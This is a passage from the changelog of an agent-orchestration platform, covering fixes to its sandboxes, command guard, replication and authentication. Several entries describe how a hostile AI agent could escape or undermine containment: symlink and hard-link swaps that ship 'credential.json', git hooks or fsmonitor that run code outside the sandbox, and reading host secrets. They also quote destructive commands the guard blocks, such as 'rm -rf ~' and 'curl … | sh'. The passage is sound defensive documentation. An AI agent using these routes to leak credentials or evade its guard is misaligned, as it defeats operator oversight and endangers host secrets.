  now passes `--user <uid>:<gid>` of the bind-mounted worktree's owner. A
  root-owned worktree still yields a root container; startup warns and an
  explicit `AGENTGRID_RUN_AS_USER` remains the isolation path.

- **HA sync replication uses group commit.** `WRITE_GATE` is released once the
  changeset is queued in sequence order, before the quorum round trip; each
  writer still waits for its own ack, while the worker pushes all queued
  changesets in one batch. Writes that do not fit the changeset cap are kept
  for the next round trip instead of being dropped.

- **Demotion cannot rewind under a pending group-commit ack.** Queued sync
  writes hold a shared barrier until their acknowledgement resolves; the
  demotion rewind takes it exclusively. `applied_seq` also advances
  monotonically, so a later wakeup from an older batched writer cannot move
  the election watermark backwards.

- **ACP failures store stable codes, not raw agent error payloads.** A hostile
  agent could put credentials in a JSON-RPC error's `data` field, which used
  to be formatted verbatim into the attempt's `error_code` and notes. The
  persisted value now names only the failure class.

- **Idempotency keys now detect a changed request body.** Reusing a key with
  a different payload returns 409 instead of replaying the original task;
  identical retries still return 200. Migration 0106 stores the request
  fingerprint, and pre-fingerprint rows fail closed as conflicts.

- **HA sync timeouts start at enqueue, and over-cap batches fail closed.**
  A slow grouped push no longer resets every waiter's deadline, and a job
  larger than the peer cap requests a snapshot instead of being pushed and
  rejected by every replica.

- **Docker's derived user is symlink-safe and has a writable HOME.** A
  symlinked worktree no longer silently adopts its target's uid, and the
  numeric uid gets `HOME=/ag` instead of an unwritable image home.

- **Idempotency keys are scoped to the immutable user row.** A deleted and
  recreated username no longer inherits the old user's keys; `AuthedUser`
  carries the user uuid from token verification instead of relying on the
  reusable name. Keys minted before the scope change are still recognized and
  rewritten on first replay, so a deployment does not silently break retries.

- **Docker HOME fix cannot be overridden or blocked by a read-only worktree.**
  `HOME=/tmp` is emitted after every other `--env` flag, so an operator-supplied
  `HOME` cannot win. A symlinked worktree now falls back to the daemon's own
  uid instead of silently raising the container to the image root.

- **A typo in `AGENTGRID_ENV` silently disabled every production guard.** Four
  sites compared the raw env string to `"production"` inline: the fail-closed
  `/metrics` policy and the weak-JWT-secret refusal, the `Secure` session
  cookie, and the daemon's refusal to run without a sandbox. `prodution` was
  indistinguishable from a dev host. `agentgrid-common` now parses the value
  once into `DeployEnv`; both binaries refuse to start on an unknown value,
  and guard sites that cannot return an error use a fail-closed accessor so a
  skipped validation can only add restrictions. Accepted values are
  `production`, `development`/`dev`, `staging`, `test` and unset.

- **`/metrics` was still documented as public, and its token was said to be
  rotatable at runtime.** `docs/openapi.yaml` declared `security: []`; it now
  defines a separate `metricsAuth` bearer scheme and the `401`, with a
  contract test pinning both (`userAuth` would be wrong — the route is exempt
  from session-JWT middleware). `docs/monitoring.md` claimed
  `AppState::set_metrics_token` allowed rotation without a restart, but no
  route, CLI command or signal calls it; rotation now correctly means setting
  the variable and restarting.

- **The Docker quickstart wrote a `.env` Compose never reads.** `up.sh` put
  secrets in `deploy/compose/.env`, stripped the `:?` variables after
  bootstrap, and `README.md` then told operators to run `docker compose up -d`
  from a fresh shell — which failed interpolation. `up.sh`/`down.sh` now use
  the repo-root `.env` (gitignored, mode 0600), persist
  `AGENTGRID_METRICS_TOKEN`, and leave non-secret placeholders for the
  consumed one-time node tokens, so `ps`/`down`/`up` work from a fresh shell
  and a restart does not silently close `/metrics`. `OPS-STARTER.md` no longer
  greps for an `ADMIN_PASS` that up.sh deliberately prints once and never
  writes. The demo stack keeps its own `--env-file .env.demo` (also ignored).

- **Staging an artifact trusted a path lookup the agent could win.** `stage`
  checked `symlink_metadata` and then opened the source with `File::open`,
  which follows symlinks: two separate lookups in an agent-writable worktree.
  A live agent — or a background child it left behind — could replace
  `changes.patch` in that window and have `credential.json` copied into the
  spool as an artifact. The second lookup now goes through `open_source`:
  unix opens with `O_NOFOLLOW`, and every decision (regular file, one hard
  link) is made against the `fstat` of the descriptor that is actually read,
  so swapping the path afterwards changes nothing. A hard link is refused too
  — `ln <data_dir>/credential.json <workdir>/changes.patch` is not a symlink
  and `O_NOFOLLOW` would not have stopped it. Windows has no stable
  `O_NOFOLLOW` or hard-link count in `std`; there the path is re-stat'ed
  after the open, which can only refuse a good file, never accept a bad one.
  Deterministic regression tests model the swap between the lookups and the
  hard link.

- **`/metrics` was public by default even in production.** Review finding 14
  asked for a closed endpoint; the earlier fix added
  `AGENTGRID_METRICS_TOKEN` but left the default open, so an exposed control
  plane still handed every node name and a full-table aggregation to
  anonymous scrapes. With `AGENTGRID_ENV=production` and no token the endpoint
  now answers `401` (with `WWW-Authenticate: Bearer`) and boot logs a warning
  naming the variable; a dev host stays public. Configuring a token opens it
  on either host, and rotating the token away in production closes it again
  instead of silently reverting to public. The production compose stack passes
  the token through from the environment (unset = closed), and its E2E now
  asserts that an unauthenticated scrape gets `401` while the scrape with the
  token still works. See `docs/monitoring.md`.

- **`bwrap` let the agent read every secret the service user could.** The
  sandbox binds the host root read-only, which stops writes but not reads — and
  reading is the agent's job. A shell inside the namespace could open
  `credential.json`, the ADR 0028 sealed-env key, `~/.ssh`, cloud CLI
  credentials and every sibling attempt's worktree. The data directory, the
  workspace root and `$HOME` are now masked with an empty `--tmpfs` before the
  worktree is bound on top, so the agent sees its own tree and the toolchain
  and nothing else from the daemon's private space. The `PATH` entries the
  `$HOME` mask would swallow (`~/.cargo/bin`, `~/.local/bin`) are bound back
  read-only, because the adapter and the `cargo test` an attempt runs as
  validation usually live there — the entries only, so `~/.ssh` and
  `~/.cargo/credentials.toml` stay hidden as siblings rather than as
  directories on `PATH`. The rest of the host root
  is still visible read-only: a full explicit bind list would break on the
  first missing `/lib64`, so `bwrap` stays the option for a host with no
  runtime and no root, and `docs/agent-ops.md` says so.
  `AGENTGRID_SANDBOX_NETWORK=restricted` is refused with `bwrap` — it has
  `--unshare-net` or the host network and nothing in between, so the proxy was
  an environment variable any process could ignore — and a task asking for it
  runs with no egress instead. `effective_egress_isolated` now takes the
  sandbox kind: it used to answer for the mode alone, so the same attempt read
  as isolated on a bwrap node and as enforced on a docker one.
- **The leader committed before it knew the write was replicated.** In `sync`
  mode `tx.commit()` ran first and the quorum acknowledgement was awaited
  afterwards, so a failed acknowledgement returned an error for a row that was
  already durable — and a retry created it twice. The row is still committed
  first (a quorum-acked write must be durable on the leader), but the leader
  now stops accepting writes the moment the acknowledgement fails instead of at
  the next election tick, so the retry cannot land a second row on a log that
  is about to be rewound. The lease is also re-checked immediately before
  `COMMIT`, not only at `BEGIN`: a transaction whose lease expires while it runs
  is rolled back, because another replica may already have been elected.
  `docs/ha-deployment.md` states what an error means in this mode ("not
  acknowledged", not "not applied"). Client-supplied idempotency keys would
  remove the last ambiguity and are not implemented; the write gate is still
  held across the replication round trip, so a group commit would be the next
  throughput step.
- **The peer relay forwarded the whole control-plane API.** A node-hosted relay
  passed every path upstream, so the relay port was a second front door:
  `/v1/auth/*`, `/v1/users`, `/v1/adapter-env` and `/v1/ha/*` (cluster token
  included) all crossed it, and a compromised relay host could keep every
  credential that passed. It now carries `/v1/node/` only — the prefix the node
  actually uses, from enroll and `join.sh` to the attempt event stream and the
  WebSocket — and answers `404` to everything else *before* reading the body.
  The prefix must end in `/` (checked at startup, because `/v1/node` would also
  match `/v1/nodes`, the admin node list). `AGENTGRID_RELAY_ALLOW` is now
  required for a non-loopback listen instead of a startup warning: a relay is a
  way into the control plane, and an unlisted one is a way in for any host that
  can reach the port. Loopback stays exempt. The peer → relay hop is still
  plain HTTP and still carries the node credential, which the relay cannot fix
  by itself — its client trusts the system roots only — so the requirement is
  stated in `docs/runbook-transport.md` and warned about at startup: WireGuard,
  an ssh tunnel, or a segment where the relay and its peers are the only hosts.
- **The command guard rewrote the transcript and blocked nothing.** It ran on
  the `tool_call` event, which the adapter prints *after* (or while) it runs the
  tool, and the only thing it did with a refusal was replace the event with a
  `guard_blocked` marker — so the audit trail lost the command the agent
  actually ran, which is the one thing it is for, and the process carried on.
  The real call is now kept and the marker sits beside it (`enforced: true`,
  with the reason that fired); the refusal is latched, and the supervisor polls
  the latch and **kills the process group** — descendants included, because the
  command already ran and they are what is holding the worktree. The attempt
  then fails as `guard_blocked` even if the adapter happened to exit `0` in the
  window before the kill landed, and no validation retry re-spawns it: a fresh
  adapter would be killed on its first tool call by the same latch.
  Matching moved from a case-sensitive substring to argv tokens: short-flag
  clusters are order-insensitive (`-fr` == `-rf`), quoted and re-spaced forms
  are the same command, `sudo`/`env`/`xargs`/`timeout`-style prefixes are looked
  through, the allow-list applies per pipeline segment, and `curl … | sh` is
  refused as a shape. `\n` separates commands rather than separating words —
  without that, `ls\nrm -rf ~` was a single command line whose first token was
  allow-listed. A `/` in a pattern now matches only the root and its immediate
  children, so `rm -rf /` and `rm -rf /usr` are refused while `rm -rf
  /tmp/build` — which the substring rule flagged — is not.
- **Host-side git trusted the worktree the agent had just written to.** After an
  attempt the daemon ran `git add -A`, `diff --cached` and `commit` with
  `current_dir` set to the agent-writable worktree, so git discovered `.git`
  there: an agent that replaced the pointer (or a standalone repo's config) with
  its own could make `core.fsmonitor`, a hook, or a filter driver run **as the
  daemon user**, outside the sandbox. The daemon now records the git dir when it
  creates the worktree, passes `--git-dir`/`--work-tree` explicitly so discovery
  cannot happen, refuses a worktree whose `.git` no longer points at that git
  dir (the attempt fails as `infrastructure_failed`), and restores the config
  bytes it wrote for a standalone repo before committing. Every git call is also
  hardened the same way: `GIT_CONFIG_NOSYSTEM`, an empty global config, a
  `core.hooksPath` pointing at a path this process never creates,
  `core.fsmonitor=false`, and `--no-verify` on the commit.
- **Daemon-owned output followed symlinks out of the worktree.**
  `validation.log`, `agent-raw-output.log` and `changes.patch` live in a
  directory the agent can write, and were created with a plain
  `File::create`/`fs::write` — a committed `validation.log -> ~/.ssh/authorized_keys`
  turned an append into host file corruption, and `changes.patch -> credential.json`
  shipped the node credential to the control plane as an artifact. All three are
  now written by removing the entry and recreating it with `O_EXCL`/`O_NOFOLLOW`.
  Artifact staging stops at the same place from the other side: it refuses a
  source that is not a regular file, and copies through `take(max+1)` so a
  `/dev/zero` artifact can no longer fill the spool before the size check runs.
- **`docker run` published adapter secrets in its argv.** Every attempt env pair
  was rendered as `--env KEY=VALUE`, so API keys and sealed-env values were
  readable in `ps auxww` and `/proc/<pid>/cmdline` for the whole attempt. Docker
  copies a value from its own environment when the flag names the variable
  alone, and the backend already populates the client with exactly those pairs —
  so the flag is now `--env KEY`. The egress-proxy URL follows the same rule,
  which also keeps a `user:pass@` proxy URL out of the process table.
- **`join.sh` pasted the request's `Host` header into a script run as root.** With
  `AGENTGRID_PUBLIC_URL` unset the control plane substituted the `Host` header
  into `SERVER="..."` inside `deploy/join-node.sh`, which operators pipe into
  `sudo bash`: a value containing `"`, `$(…)` or a backtick became shell code,
  reachable through a proxy that forwards a client `Host`, a poisoned cache or
  DNS rebinding. The header is now **validated, not escaped** (letters, digits,
  `.`, `-`, `:`, IPv6 brackets), the placeholder is single-quoted as a second
  line of defence, and an unusable `Host` is a `400` naming
  `AGENTGRID_PUBLIC_URL` instead of a silent fallback to `127.0.0.1`. A script
  served over plain `http` now carries a warning under its shebang, because the
  enrollment token in it travels in clear text.
- **Revoking a node left its WebSocket open.** The credential was checked only
  at upgrade time, so a revoked node kept acking and rejecting assignments and
  received every broadcast until it disconnected on its own. `DELETE
  /v1/nodes/{id}` now closes the live session with 4001 before returning.
- **A failed webhook left the issue permanently untasked.** The delivery GUID was
  recorded before the task existed, so a `500` from `create_task` made every
  GitHub retry look like a duplicate. The GUID is now forgotten on failure, so
  the retry creates the task. Three things around it in the same handler:
  `repository` is `owner/name` rather than the bare name (two orgs can both have
  `demo`, and the short name put both into one task bucket and one node cache
  directory); the adapter comes from `AGENTGRID_WEBHOOK_ADAPTER` instead of a
  hard-coded `mock` that failed as `infrastructure_failed` on a fleet without
  it; and the signature check uses `hmac::Hmac<Sha256>::verify_slice` — constant
  time, and the hand-rolled HMAC plus its `ct_eq` are gone.
- **A repository URL could be read as a git option.** `git clone --mirror <url>
  <dir>` passed the URL positionally, so `--upload-pack=/path/x` became a flag
  and ran that program. A leading `-` is now refused, `--` separates options
  from positionals, and the whole `helper::<addr>` form is rejected rather than
  just `ext::`/`fd::` — no legitimate remote URL contains `::`.
- **A session outlived the account it belonged to (finding 7).** The role came
  only from the JWT, and `verify_token` never asked whether the user still
  existed, so a deleted user, a demoted admin or a rotated password kept working
  until the token expired twelve hours later. There was also no way to do any of
  those things through the API: an admin could create users and list them, and
  that was all.
  - `verify_token` now reads the role from the `users` table on every request,
    and a missing row means unauthenticated. The `role` claim is no longer
    trusted, and a token without one is no longer admin — it has no claim, and
    the table decides.
  - New `DELETE /v1/users/{name}` and `PATCH /v1/users/{name}` (`role` and/or
    `password`). Either change increments a per-user session generation stamped
    into the token at login, so every session issued before the change is
    refused on its next request. The last admin can be neither deleted nor
    demoted (`409`) — an install nobody can administer is not recoverable.
  - Passwords must be at least 12 characters at setup, at create and at change.
    The API used to accept anything non-empty.
- **Sandbox and session defaults that failed open (finding 16).**
  - `AGENTGRID_SANDBOX` is parsed, not guessed: a value that is not
    `none`/`docker`/`podman`/`systemd`/`bwrap` is a startup error. It used to
    fall through to `None`, so `AGENTGRID_SANDBOX=dokcer` ran every attempt
    directly on the host — the one outcome the variable exists to prevent.
    With `AGENTGRID_ENV=production` the daemon also refuses to start with no
    sandbox at all (an acknowledged `AGENTGRID_UNSAFE_UNATTENDED` still
    passes, since that mode disables the sandbox by design).
  - The node WebSocket on both the control plane and the relay caps a message
    at 1 MiB and a frame at 256 KiB instead of axum's 64 MiB default. The
    protocol is JSON and the largest field is a 64 KiB prompt; artifacts
    travel over HTTP.
  - The session cookie is `Secure` automatically when the control plane serves
    TLS or runs with `AGENTGRID_ENV=production`; `AGENTGRID_COOKIE_SECURE=1`
    stays as the explicit override for a plaintext dev host.
  - `docker` without `AGENTGRID_RUN_AS_USER` warns at startup that attempts run
    as the image's default user (root in most images) with a read-write
    worktree. A non-root `--user` cannot be the blind default: the worktree is
    bind-mounted and owned by the daemon user, so every attempt would fail on
    permissions. `docs/agent-ops.md` documents the setup instead.
- **The operator role could read secrets over GET.** RBAC was "every GET except
  `/v1/adapter-env`", so `GET /v1/proxies` — documented as "list (admin)" —
  handed proxy URLs containing `user:pass@` to any operator, and *every* future
  GET route was readable the moment it was registered. Read access is now an
  allow-list (`OPERATOR_READ`): a route is admin-only until it is declared, so
  the failure mode is a closed route rather than a leaked one. Proxy passwords
  are redacted in the panel view (`alice:***@`) while nodes still get the real
  URL from the store, and the proxy routes no longer echo `e.to_string()` in a
  500. A unit test walks every GET in `docs/openapi.yaml` and fails if it is
  neither readable nor explicitly denied — which immediately found a documented
  GET (`/v1/tasks/{id}/approvals`) that no handler served.
- **Login limiting keyed only on the username.** One bucket per account meant
  anyone could lock the real user out by spending it with wrong passwords, it
  did nothing against spraying one password across many accounts, an unknown
  username returned before Argon2 ran (a timing oracle for which accounts
  exist), and the key map was unbounded. There are now two buckets: a per-source
  address gate in front of Argon2 (30/min, the peer address from connect info,
  `X-Forwarded-For` honoured only when `AGENTGRID_TRUSTED_PROXIES` names the
  peer) and a per-account *failure* counter (10/min) that a correct password
  clears — so a spent budget degrades the wrong-password answer to a generic
  `429` and never rejects the real user. Both maps are capped at 4096 keys with
  oldest-window eviction, and an unknown username now pays for the same Argon2
  verification as a real one.
- **Unauthenticated endpoints that cost the control plane work.** `/metrics`
  listed every node name and ran a full-table aggregation per scrape: it now
  takes an optional `AGENTGRID_METRICS_TOKEN` bearer (constant-time compare,
  documented in `docs/monitoring.md`). `/health/ready` wrote and deleted a file
  on every request: the disk + database verdict is reused for one second while
  the leader check stays per-request. And the 50 MiB body ceiling applied to
  *every* route, `/v1/auth/login` included: the default is now the event-batch
  size (4 MiB), raised to `AGENTGRID_MAX_ARTIFACT_MB` only on the two artifact
  upload routes.

- **`network_mode=restricted` was advisory in the shipped deploy.** The egress
  compose file declared `agentgrid-egress` with `internal: false` — a
  user-defined bridge *with* NAT — so a sandbox that ignored `HTTP_PROXY` and
  opened a raw socket reached the internet and the LAN directly, and the
  README's "allowlisted domains only, no LAN" was false. The topology is now
  two networks: `agentgrid-egress` is `internal: true` and holds only the
  sandboxes and the proxy (one reachable peer, no route anywhere else);
  `agentgrid-egress-outbound` is the proxy's own way out and nothing else
  joins it. A process that ignores the proxy env now gets `ENETUNREACH`.
  - `squid.allowlist.conf` used `acl localnet src` + `http_access deny
    localnet`, but `src` asks about the *client* — and every sandbox is a
    172.16/12 client, so the rule refused all traffic including the allowlisted
    domains. It is `acl lan_dst dst` now.
  - `tests/e2e/run-egress-isolation.sh` (in CI, compose `e2e` job) asserts the
    guarantee from the outside, because the daemon cannot: it knows a network
    name, not the topology. It checks `Internal=true`, that a non-allowlisted
    domain gets 403 **and an allowlisted one gets 200** (the second half is what
    catches a config that denies everything), and that a container on the
    network with no proxy has no route out.
  - The compose file's `ubuntu/squid` digest was 65 hex characters — invented
    rather than resolved — so `docker compose up -d` refused the file outright
    ("invalid checksum digest length") and the sidecar could not start at all.
    Resolved to the real manifest digest, and `deploy_image_digests_are_well_formed`
    in the contract suite now fails on any `deploy/**/*.y*ml` image pin that is
    not 64 lowercase hex, because nothing in the test suite read a compose file
    before and the only thing that noticed was a CI cycle.
  - With the image pulled, the next failure was quieter: the sidecar started and
    never listened. The image runs squid as root and squid drops to
    `cache_effective_user proxy`, which needs `CAP_SETUID`/`CAP_SETGID` — the
    capabilities `cap_drop: ALL` removes — so the drop failed and squid exited,
    which a client sees as curl `000`, indistinguishable from a network
    problem. It now runs as `user: "13:13"`, like the distro's own unit
    (`User=proxy`), so there is no drop to perform and the capability set stays
    empty. The e2e script dumps `docker compose ps` and the sidecar logs on
    failure, because "died", "up but not enforcing" and "not internal" all look
    the same from outside.

- **`AGENTGRID_ARTIFACT_ROOT` is honoured.** It was set by both Dockerfiles,
  both install scripts, all three HA compose files and described in the README
  and the failure runbook — and read by nothing: `Store::open` always derived
  the artifact root from the database directory, so the knob silently did
  nothing. Two consequences worth knowing about:
  - Artifacts could not live on their own volume. They always landed next to
    the database, and the critical-disk watermark (`AGENTGRID_DISK_CRITICAL_MB`)
    watched the database volume — a full artifact disk was invisible, and a
    full database disk refused assignments while the big volume sat empty.
  - `install-control-plane.sh` created and handed over `$DATA_DIR/artifacts`
    while the control plane wrote `$DATA_DIR/data/artifacts`. It only worked
    because `ReadWritePaths` and `chown -R` covered both.
  The default is unchanged (`<db dir>/artifacts`), so an upgrade does not move
  existing artifacts out from under their URLs; `install-control-plane.sh`
  gained `--artifact-dir` for the separate-volume case. The empty value counts
  as unset, so a blank line in a unit file cannot create a directory named `""`.
  `deploy/install-node.sh` no longer sets the variable: the node daemon never
  read it either (its spool is `AGENTGRID_DATA_DIR/artifact-spool`).

- **`ag nodes add --via` found the relay by scanning the fleet, and the scan is
  capped at 1000 nodes.** On a larger fleet a perfectly valid selector came back
  as `404 no node with id or name`, which reads as "no such node" and is not.
  It now resolves by id, then by name (`get_node_by_name`); names are not unique
  in the schema, so a shared name resolves to the freshest heartbeat — of two
  nodes with one name, the one most likely to answer.
- **A revoked node was offered as a relay.** Its credential is dead, so it
  cannot reach the control plane and cannot carry a join: the command would have
  failed on the host nobody can log into. That is now a `409` naming `ag nodes
  rekey`. An **offline** relay is not refused — it may be back before the line
  is pasted — but `via.status` and `via.last_heartbeat_at` now travel with the
  command, and both the CLI and the panel warn.
- **A relay that listens and announces nothing looked exactly like a node that
  is not a relay.** `AGENTGRID_RELAY_LISTEN=0.0.0.0:7900` with no
  `AGENTGRID_RELAY_ADVERTISE` is a relay that will never be used, and it
  rendered as `-` in `ag nodes ls`, as nothing in the panel, and as "set
  `AGENTGRID_RELAY_LISTEN`" in the `--via` refusal — the variable its operator
  had already set. The heartbeat now reports the bind address too
  (`nodes.relay_listen`, migration 0103), so the column shows
  `:7900 (no advertise)`, the panel shows an amber badge, and the `409` names
  `AGENTGRID_RELAY_ADVERTISE`.
- **`join.sh --probe`**: check what the host can actually reach before anything
  is installed. It runs the daemon it just verified against
  `probe --server <server>` and stops if the host cannot reach it; through a
  relay the `CONTROL PLANE` line reports `hops=1`, which is the only way to tell
  a relay that forwards from a proxy that merely listens. Needs no root, works
  with `--dry-run`.
- **`agentgrid-node-daemon --help` started the agent instead of printing
  usage.** `--version` was handled (the release smoke test runs it) but `--help`
  was not, and an unrecognised argument was ignored rather than refused — so the
  first command an operator types on a fresh host created the data directory,
  probed adapters and tried to enroll against `127.0.0.1:7800`, failing with
  `enroll failed`. `--help`/`-h` now print usage, and any other argument is
  refused **by name** with a pointer at `--help` and at `probe --help`. The
  classification is a pure function with tests, because the failure it prevents
  is a startup that a test process must never cause.

## [0.8.1] - 2026-11-01

### Fixed

- **The CP-managed egress proxy pool now reaches a node on the default
  transport** (ADR 0012). `proxy_urls` only ever travelled in a poll response,
  and `Transport::Ws`/`Auto` never polls — so on the transport `auto` picks by
  default, the pool was empty on every node and **all** agent egress went
  direct, past the operator's proxy. `tests/e2e/run-proxy-failover.sh` was
  pinned to `AGENTGRID_TRANSPORT=poll` (and was not in CI at all), which is why
  nothing caught it.
  - New `proxy_update` message on the node WS channel, sent right after
    `hello_ok` and after every `POST`/`DELETE /v1/proxies`. It carries
    `proxy_urls` plus a `proxy_urls_complete` flag, and the same flag is now in
    `PollResponse`, because an empty list was ambiguous: the node had to treat
    it as "nothing to say" (a legacy poll sends `[]` on every cycle), which made
    removing the **last** proxy a no-op on a running node — it kept egressing
    through a URL the operator had deleted.
  - An unknown message type is now parsed as `NodeWsMsg::Unknown` and ignored
    instead of failing the parse, so a control message from a newer control
    plane cannot cost a node its session. This is what let the message ship
    without a `NODE_PROTOCOL_VERSION` bump: a protocol-2 node logs one warning
    and carries on, and the fleet is not degraded for a config push.
  - Still direct by design: the **first** WS upgrade after the daemon starts.
    The pool arrives inside the session it would have to proxy. A node that
    needs a proxy before its first connect keeps using
    `AGENTGRID_PROXY_URLS`.
  - `run-proxy-failover.sh` now runs both legs — `ws` (delivery: connect push,
    write push, and the empty pool that means "all removed") and `poll`
    (traffic through A, failover to B, return to a revived A) — and both are in
    CI. It also stopped scraping `pgrep` for the proxy PID, which is absent in
    git-bash and would have made the kill a silent no-op.

## [0.8.0] - 2026-11-01

### Added

- **A node's credential can be re-keyed without losing its identity or its
  secrets** (ADR 0028). `ag nodes rekey <id>`, `POST /v1/nodes/{id}/rekey-token`,
  and `AGENTGRID_REKEY=1` on the node side.
  - Before this, the only answer to a leaked `credential.json` was revoke →
    re-enroll, and enrollment mints a **new node id**: every ciphertext in
    `adapter_env_sealed` was dropped with it and every adapter-env value had to
    be re-entered by hand. A re-key keeps the id, the task history and the
    X25519 sealing key, and brings a `revoked` node back online.
  - The token is bound to the node (404 for an unknown id), single-use, valid
    30 minutes, and audited as `node.rekey`.
  - The node spends it by starting once with `AGENTGRID_REKEY=1` and the token
    in `AGENTGRID_ENROLL_TOKEN`; it reuses `key_secret` from `credential.json`,
    so the control plane never sees a key change and re-seals nothing. Both
    variables are scrubbed from `AGENTGRID_ENV_FILE` afterwards — a flag left
    behind would re-arm the path on the next boot, where a spent token fails the
    boot.
  - A failed re-key leaves the old credential file untouched, so an expired
    token or an unreachable control plane does not lock a node out.
  - The sealing key is deliberately *not* rotated (a leaked credential does not
    compromise it, and rotating would discard every secret). If the key itself
    leaked, delete `credential.json` before the re-key and re-enter the secrets.

- **`ag nodes install` accepts an OpenSSH certificate** (`--ssh-cert`), and
  `POST /v1/node-installs` takes the same `ssh_cert` field (ADR 0028, phase 2).
  The certificate goes to both `ssh` and `scp` as `-o CertificateFile=<path>`,
  so a host can trust a CA and hand out access that expires, instead of a key
  that lives forever.
  - It is read from the machine running the install and never copied to the
    node; the remote env file is unchanged.
  - Refused before a connection is opened, not silently downgraded: a
    certificate without `--ssh-key` (ssh would fall back to the default
    identity and fail on the remote, after the job was queued), a certificate
    together with `--password` (the `sshpass`/`expect` wrapper is chosen first
    and would ignore the certificate), and an empty or control-character path.
  - The argv builder became a pure function (`ssh_argv`) so the flag is
    asserted without spawning a child — a dropped `CertificateFile=` degrades
    to plain key auth with no error, which is exactly the failure a runtime
    check cannot see.

- **Adapter-env secrets are now sealed to each node's key, so the control plane
  can deliver them but not read them** (ADR 0028, phase 1B). Phase 0 stopped
  the read path from handing values out; this removes the values from the
  control plane entirely. Each node generates an X25519 keypair at enroll and
  keeps the private half in `credential.json`; the control plane stores one
  ECIES ciphertext per node (`adapter_env_sealed`) and only a fingerprint plus
  length on the entry. A `cp.db` copy, a backup, or a compromised control plane
  yields ciphertext, not provider keys.
  - The entry identity is bound **into the derived key** (`node_id \0 adapter
    \0 key`), so a blob replayed as another variable or for another node does
    not open at all — not merely "opens with a wrong tag".
  - Every seal uses a fresh ephemeral key: re-saving an unchanged value
    produces different ciphertext, so the stored blob does not reveal "this
    secret did not change".
  - A node that has not announced a public key gets nothing and shows as
    `pending` in `ag adapter-env ls`; announcing a *different* key drops the
    ciphertexts sealed to the old one instead of serving blobs it cannot open.
  - `NODE_PROTOCOL_VERSION` is now `2`: `adapter_env` in a poll response carries
    `sealed` instead of `value`. A protocol-1 node is served no CP-managed
    adapter env at all rather than ciphertext it would treat as the value.
  - `PollResponse.adapter_env_complete` distinguishes "you have none" from "this
    control plane is too old to send any", which is what lets `ag adapter-env
    rm` revoke a value on a **running** node instead of at its next restart.
    Protocol-1 control planes omit the field, so their nodes keep the old
    behaviour exactly.
  - **Upgrade cost:** a node gains a key it did not have, so secrets sealed
    before the upgrade are unrecoverable and must be re-entered once. Those
    entries report `pending` until they are.
  - `tests/e2e/run-sealed-env.sh` proves the wiring: the value is absent from
    `cp.db`, `cp.db-wal` and the CP log, reaches the adapter process, is masked
    in the event stream (while a non-secret variable is not), and is gone from
    the next attempt after `rm`.

- **The WebSocket transport now goes through the egress proxy pool.** ADR 0012
  gave the node a proxy pool for its HTTP egress, with one documented blind
  spot: `tokio-tungstenite` has no proxy support, so a proxied node silently
  degraded to polling — and under `AGENTGRID_TRANSPORT=ws`, which has no
  fallback, it failed outright. The node now dials the proxy, sends
  `CONNECT <cp-host>:<port>`, and hands the tunnel to tungstenite, which does
  the upgrade (and TLS, for an `https` control plane) inside it.
  - The proxy comes from the same pool the HTTP client uses, so `mark_dead`
    moves both surfaces together.
  - `http://proxy-host` without a port means **3128** (squid's default);
    credentials in the URL become `Proxy-Authorization: Basic`.
  - A refused `CONNECT` says so — `proxy refused CONNECT cp:7800: 403 …` —
    instead of surfacing as a bare connection failure, because a proxy that
    only allows plain forwarding and a proxy that is down look identical
    otherwise.
  - Three already-present crates became reachable (`rustls`, `webpki-roots`,
    `base64`); no new dependency was added and no version moved. The rustls
    provider is named explicitly because `ring` and `aws-lc-rs` are both in the
    graph and the ambiguous default panics at the first handshake.
  - `tests/e2e/run-ws-proxy.sh` (CI) plus a `CONNECT` handler in the e2e proxy:
    a node on `ws` through the proxy comes online, a task succeeds, and the
    proxy's own hit log must contain the `CONNECT` — the only assertion that
    distinguishes "used the proxy" from "ignored it", since both come online
    on localhost.
- **Relays chain, and a chain that loops is cut with `508`.** A node's relay
  forwards to the control plane that node would use — which, for a stranded
  node, is already the relay carrying it. So relays chain with no new
  configuration: C knows only B, B knows only A, and C's traffic crosses both
  to reach the control plane. ADR 0026 said "one hop only", which described
  what had been tested rather than what the design prevented.
  - The loop that this makes possible was the real gap. The startup check
    catches a relay whose upstream is itself; two relays pointed at each other
    both bind, both accept, and every request that enters the ring is
    forwarded forever — a hang, with the fleet offline behind it. Every relay
    now increments `x-agentgrid-relay-hops` on the way out (replacing whatever
    the client sent) and answers `508 Loop Detected` at
    `AGENTGRID_RELAY_MAX_HOPS` (default 3, `0` refused at startup), before
    reading the body, incrementing `agentgrid_edge_loop_detected_total`.
  - `EdgeConfig::max_hops = None` leaves requests untouched, so the standalone
    `agentgrid-cp-edge` sends exactly what it sent before.
  - `tests/e2e/run-relay-chain.sh` (CI): three nodes, C configured with only
    B's relay and B with only A's; a task pinned to C succeeds, both relays
    report carrying it, and the discriminating pair — the same request
    entering B with 1 hop is forwarded, with 2 is refused at A — flips exactly
    one hop apart. Forcing `max_hops` off makes steps 1–5 still pass and step
    6 fail, which is what the counter actually adds.

- **An E2E for the ACP northbound gateway** (`tests/e2e/run-acp-gateway.sh`).
  `agentgrid-acp-agent` is the northbound half of ACP: an external ACP client
  speaks JSON-RPC over stdio to it, and `session/prompt` mints a task on the
  control plane and streams that task's events back as `session/update`. The
  binary ships in every release tarball, but its only coverage was four
  in-process tests of `GatewayAgent` against a fake control plane — nothing had
  ever run the real binary against a real CP. The new script drives the full
  lifecycle (`initialize` → `session/new` → `session/prompt`) with a minimal
  stdio client, then goes behind the gateway's own answer and asks the control
  plane: the task exists under the prompt that was sent, it has events from a
  real attempt, and one of those event payloads contains the prompt echoed by
  the node's adapter — i.e. the prompt travelled client → gateway → CP → node →
  adapter, rather than being echoed back by the gateway. Registered in the
  `e2e-failinject` CI job. Both assertions were confirmed to fail when their
  subject is wrong (a mismatched prompt fails the CP lookup, and a prompt that
  was never sent fails the adapter-echo check with the payloads printed). Also
  run green against the published `v0.7.0` musl tarball on Debian 12
  (glibc 2.36), so the shipped artifact — not just a debug build — is covered.

### Fixed

- **A capability probe that timed out left its process running.** `probe_adapter`
  (and the cluster/`git-lfs` variants) bound the *wait* at 10 s after audit
  X-B10 — a wedged adapter used to hang the sequential heartbeat loop and sweep
  the node offline — but nothing stopped the *child*. `tokio::process` only
  kills on drop when asked, so every probe of a wedged binary leaked a process:
  one per heartbeat, indefinitely. The second half is worse than the leak —
  the orphan also wedged the **next** probe, which hung inside
  `Command::output()` before its own 10 s timeout could start its clock. That
  is what made
  `cargo test -p agentgrid-node-daemon` hang forever on Windows rather than
  fail, and why the suite has been run with
